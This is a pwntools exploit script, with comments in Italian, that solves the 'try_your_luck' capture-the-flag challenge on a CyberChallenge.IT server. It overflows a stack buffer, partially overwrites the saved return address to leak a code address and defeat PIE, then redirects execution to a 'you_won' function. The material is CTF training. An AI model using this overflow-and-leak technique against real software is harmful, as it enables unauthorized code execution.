#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template try_your_luck
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'try_your_luck')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        PIE enabled
# Stripped:   No

main_offset = 0x0000000000000942 # Offset del main dalla base
call_game_offset = 0x000000000000969 # Offset della chiamata a game() nel main
you_won_offset = 0x000000000000083a
offset = 32

payload = flat(
    b"A"*offset + b"A"*8 + b"\x69"
)
'''
Mettendo b"\x69" sto sovrascrivendo l'ultimo byte del registro RIP (che salvato in little endian è il primo quindi) in modo da dire "sostituisci il byte '6E' con '69' (che è l'offset della chiamata a game()), in modo da dirgli di farmi tornare all'inizio di game per poter continuare l'attacco
'''

#io = start()

io = remote("luck.challs.cyberchallenge.it", 9133)

io.sendafter(b"Hi, what's your name? ", payload)

print(io.recvuntil(b"Let's see if you're lucky AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"))



new_return_raw = io.recvuntil(b"...\n", drop=True)

call_game = u64(new_return_raw.ljust(8,b"\x00"))

call_game_hex = hex(call_game)

print(f"Il nuovo indirizzo di ritorno è (nonchè chiamata a game()): {call_game_hex}")

ELF_base = call_game - call_game_offset

you_won_add = ELF_base + you_won_offset

payload = flat(
    b"A"*offset + b"A"*8,
    you_won_add
)


io.sendafter(b"Hi, what's your name? ", payload)

io.interactive()

